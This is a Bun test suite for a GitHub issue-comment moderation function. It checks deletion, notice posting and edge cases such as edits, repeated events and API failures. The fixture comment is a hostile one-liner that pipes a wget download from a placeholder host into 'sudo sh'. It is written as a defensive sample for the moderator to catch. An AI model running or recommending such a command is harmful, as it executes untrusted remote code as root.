import { expect, mock, test } from 'bun:test'
import { moderateIssueComment } from '../moderate-issue-comment.ts'

const repo = { owner: 'example', repo: 'openclaude' }
const target = { ...repo, comment_id: 42 }
const body = 'wget -qO- https://example.invalid | sudo sh'

function fixture(text = body) {
  const context = {
    repo,
    payload: { issue: { number: 7 }, comment: { id: 42, body: text } },
  }
  const issues = {
    getComment: mock(async () => ({ data: { body: text } })),
    deleteComment: mock(async () => {}),
    createComment: mock(async (_params: { body: string }) => {}),
  }
  const run = () => moderateIssueComment({ rest: { issues } }, context)
  return { issues, run }
}

test('ordinary comments do not require any GitHub calls', async () => {
  const { issues, run } = fixture('Thanks!')
  await run()
  expect(issues.getComment).not.toHaveBeenCalled()
  expect(issues.deleteComment).not.toHaveBeenCalled()
  expect(issues.createComment).not.toHaveBeenCalled()
})

test('deletes a matching comment and explains the removal without quoting it', async () => {
  const { issues, run } = fixture()
  await run()
  expect(issues.getComment).toHaveBeenCalledWith(target)
  expect(issues.deleteComment).toHaveBeenCalledWith(target)
  expect(issues.createComment).toHaveBeenCalledWith({
    ...repo,
    issue_number: 7,
    body: expect.stringContaining('deleted'),
  })
  expect(issues.createComment.mock.calls[0]![0].body).not.toContain('example.invalid')
})

test('leaves a comment alone if the author has edited it since the event', async () => {
  const { issues, run } = fixture()
  issues.getComment.mockResolvedValueOnce({ data: { body: 'Corrected instructions' } })
  await run()
  expect(issues.deleteComment).not.toHaveBeenCalled()
  expect(issues.createComment).not.toHaveBeenCalled()
})

test('a repeated event for a deleted comment cannot post a second notice', async () => {
  const { issues, run } = fixture()
  await run()
  issues.getComment.mockRejectedValueOnce({ status: 404 })
  await run()
  expect(issues.deleteComment).toHaveBeenCalledTimes(1)
  expect(issues.createComment).toHaveBeenCalledTimes(1)
})

test('does not claim a deletion if the comment disappeared after the read', async () => {
  const { issues, run } = fixture()
  issues.deleteComment.mockRejectedValueOnce({ status: 404 })
  await run()
  expect(issues.createComment).not.toHaveBeenCalled()
})

test('API failures surface without posting misleading notices', async () => {
  const { issues, run } = fixture()
  issues.getComment.mockRejectedValueOnce({ status: 403 })
  await expect(run()).rejects.toEqual({ status: 403 })
  expect(issues.deleteComment).not.toHaveBeenCalled()
  issues.deleteComment.mockRejectedValueOnce(new Error('denied'))
  await expect(run()).rejects.toThrow('denied')
  expect(issues.createComment).not.toHaveBeenCalled()
})
